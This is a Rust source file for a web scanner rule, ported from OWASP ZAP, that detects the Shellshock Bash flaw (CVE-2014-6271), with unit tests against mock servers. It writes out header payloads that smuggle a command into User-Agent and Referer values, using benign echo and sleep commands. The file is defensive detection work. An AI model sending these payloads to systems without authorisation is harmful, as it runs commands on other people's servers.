//! Shellshock (CVE-2014-6271) detection.
//!
//! Ported from OWASP ZAP's `ShellShockScanRule` (zap-extensions `ascanrules`,
//! plugin 10048, Apache License 2.0). A CGI script that passes a request header
//! into a Bash environment runs the trailing command in a crafted value. The
//! rule sends the probe in the User-Agent and Referer headers and confirms two
//! ways: the server echoes a unique marker (content check), or it pauses for a
//! requested time (timing check, confirmed across repeats). It is intrusive: it
//! runs a command on the server and makes it wait. Redirects are not followed.

use std::time::Duration;

use oxytalon_model::{Confidence, Severity};

use super::common::request_line_of;
use crate::raw::split_head_body;
use crate::rule::{AlertDef, Cx};
use crate::timing::{self, Timing};

static ALERT: AlertDef = AlertDef {
    alert_ref: "10048",
    name: "Remote OS Command Injection (Shellshock, CVE-2014-6271)",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 78,
    wasc: 31,
    description: "A request header is passed into a Bash environment by a CGI handler, so a \
        crafted header value runs an arbitrary command on the server (the Shellshock flaw, \
        CVE-2014-6271).",
    solution: "Patch Bash to a version that fixes CVE-2014-6271 and the related function-parsing \
        flaws, and avoid passing request data into shell environments.",
    references: &["https://nvd.nist.gov/vuln/detail/CVE-2014-6271"],
};

static ALERTS: [&AlertDef; 1] = [&ALERT];

/// Headers a CGI handler commonly exports into the environment.
const HEADERS: &[&str] = &["User-Agent", "Referer"];

/// A marker that will not occur by chance; if it comes back the header value
/// ran as a command.
const MARKER: &str = "oxytalon-shellshock-4d9f2";

/// The content-check value for `header`: makes a vulnerable CGI print a plain
/// header and the marker into the response.
fn echo_payload() -> String {
    format!("() {{ :;}}; echo; echo; echo {MARKER};")
}

/// The timing-check value: pauses for `secs` seconds.
fn sleep_payload(secs: u64) -> String {
    format!("() {{ :;}}; /bin/sleep {secs}")
}

/// `raw` with `name` set to `value` (any existing instance dropped), keeping
/// the request line and body.
fn with_header(raw: &[u8], name: &str, value: &str) -> Vec<u8> {
    let (head, body) = split_head_body(raw);
    let text = String::from_utf8_lossy(head).into_owned();
    let lower = format!("{}:", name.to_ascii_lowercase());
    let added = format!("{name}: {value}");
    // The head keeps its trailing CRLFCRLF, so split gives
    // [request-line, headers…, "", ""]; drop any old instance of `name` and
    // insert ours before the two blank tail elements.
    let mut lines: Vec<String> = text
        .split("\r\n")
        .filter(|l| !l.to_ascii_lowercase().starts_with(&lower))
        .map(|l| l.to_string())
        .collect();
    let at = lines.len().saturating_sub(2);
    lines.insert(at, added);
    let mut out = lines.join("\r\n").into_bytes();
    out.extend_from_slice(body);
    out
}

/// Confirm a time-based pause in `header` across repeated rounds.
async fn timed(cx: &Cx<'_>, header: &str) -> Option<(String, u128)> {
    let base = cx.base_request();
    for &secs in timing::delays(cx.strength()) {
        let delay = Duration::from_secs(secs);
        let mut rounds = Vec::new();
        for _ in 0..2 {
            if cx.stopped() {
                return None;
            }
            let slow = cx
                .send_delayed(with_header(base, header, &sleep_payload(secs)), delay)
                .await
                .ok()?;
            let control = cx
                .send(with_header(base, header, &sleep_payload(0)))
                .await
                .ok()?;
            rounds.push((slow.duration, control.duration));
        }
        if timing::attributable(delay, &rounds) == Timing::Confirmed {
            return Some((sleep_payload(secs), rounds[0].0.as_millis()));
        }
    }
    None
}

async fn run(cx: &Cx<'_>) {
    let base = cx.base_request();
    for header in HEADERS {
        if cx.stopped() {
            return;
        }
        // Content check: a vulnerable CGI echoes the marker.
        let payload = echo_payload();
        if let Ok(resp) = cx.send(with_header(base, header, &payload)).await {
            let in_body = resp.body_str().contains(MARKER);
            let in_head = resp.headers.iter().any(|(_, v)| v.contains(MARKER));
            if in_body || in_head {
                cx.report(
                    ALERT
                        .raise(Some(MARKER.to_string()), request_line_of(&resp))
                        .confidence(Confidence::High)
                        .other_info(format!("the {header} header was executed by the server"))
                        .payload(format!("{header}: {payload}")),
                    &resp,
                );
                return;
            }
        }
        // Timing check (intrusive): the server pauses for the requested time.
        if let Some((payload, ms)) = timed(cx, header).await {
            // Re-send once to attach an evidence flow for the finding.
            if let Ok(resp) = cx.send(with_header(base, header, &payload)).await {
                cx.report(
                    ALERT
                        .raise(
                            Some(format!(
                                "the server paused ~{ms} ms when the {header} header asked it to"
                            )),
                            request_line_of(&resp),
                        )
                        .other_info(format!("time-based confirmation via the {header} header"))
                        .payload(format!("{header}: {payload}")),
                    &resp,
                );
                return;
            }
        }
    }
}

probe_rule!(ShellShock, "active/shellshock", "Shellshock (CVE-2014-6271)", zap: 10048, cwe: 78, wasc: 31,
    Injection, Page, ALERTS, run, intrusive: true);

#[cfg(test)]
mod tests {
    use super::super::testkit::*;
    use super::*;
    use crate::policy::Strength;
    use crate::probe::Response;

    fn req() -> Vec<u8> {
        b"GET /cgi-bin/status HTTP/1.1\r\nHost: h\r\nUser-Agent: test\r\n\r\n".to_vec()
    }

    #[test]
    fn with_header_replaces_and_keeps_shape() {
        let raw = b"GET /x HTTP/1.1\r\nHost: h\r\nUser-Agent: old\r\n\r\n";
        let out = with_header(raw, "User-Agent", "new");
        let s = String::from_utf8(out).unwrap();
        assert_eq!(s.to_lowercase().matches("user-agent:").count(), 1);
        assert!(s.contains("User-Agent: new"));
        assert!(s.ends_with("\r\n\r\n"));
    }

    #[tokio::test]
    async fn echo_marker_is_found() {
        let (f, _) = run_with(&ShellShock, req(), html(200, "ok"), Strength::Low, |r| {
            // A vulnerable CGI runs the injected command and echoes the marker.
            if r.header("user-agent").is_some_and(|ua| ua.contains("() {")) {
                html(200, &format!("header output\n{MARKER}\n"))
            } else {
                html(200, "ok")
            }
        })
        .await;
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].confidence, Confidence::High);
    }

    #[tokio::test]
    async fn safe_server_is_quiet() {
        let (f, _) = run_with(&ShellShock, req(), html(200, "ok"), Strength::Low, |_| {
            html(200, "ok")
        })
        .await;
        assert!(f.is_empty());
    }

    #[tokio::test]
    async fn timing_confirmation_is_found() {
        let (f, _) = run_with(&ShellShock, req(), html(200, "ok"), Strength::Low, |r| {
            let ua = r.header("user-agent").unwrap_or_default();
            let mut resp: Response = html(200, "ok");
            // A vulnerable CGI sleeps for the requested seconds.
            if let Some(rest) = ua.split("/bin/sleep ").nth(1) {
                let secs: u64 = rest.trim().parse().unwrap_or(0);
                resp.duration = Duration::from_millis(secs * 1000 + 40);
            }
            resp
        })
        .await;
        assert_eq!(f.len(), 1);
    }

    #[test]
    fn rule_is_intrusive() {
        use crate::rule::ActiveRule;
        assert!(ShellShock.intrusive());
    }
}
